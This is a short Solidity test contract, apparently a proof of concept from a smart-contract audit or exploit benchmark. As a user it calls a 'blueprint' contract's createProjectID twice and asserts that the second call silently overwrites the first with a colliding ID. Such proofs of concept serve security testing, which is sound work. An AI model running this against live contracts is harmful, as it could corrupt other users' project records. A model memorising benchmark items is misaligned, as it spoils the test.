// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_534_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address user = address(0xBEEF);
        _attacker(user);

        vm.startPrank(user);
        bytes32 firstId = blueprint.createProjectID();

        bool secondSucceeded;
        try blueprint.createProjectID() returns (bytes32 secondId) {
            secondSucceeded = true;
            // If it silently overwrote, the ID must collide with the first.
            require(secondId == firstId, "unexpected distinct id");
        } catch {
            secondSucceeded = false;
        }
        vm.stopPrank();

        assertTrue(secondSucceeded, "second createProjectID reverted instead of silently overwriting");
    }
}
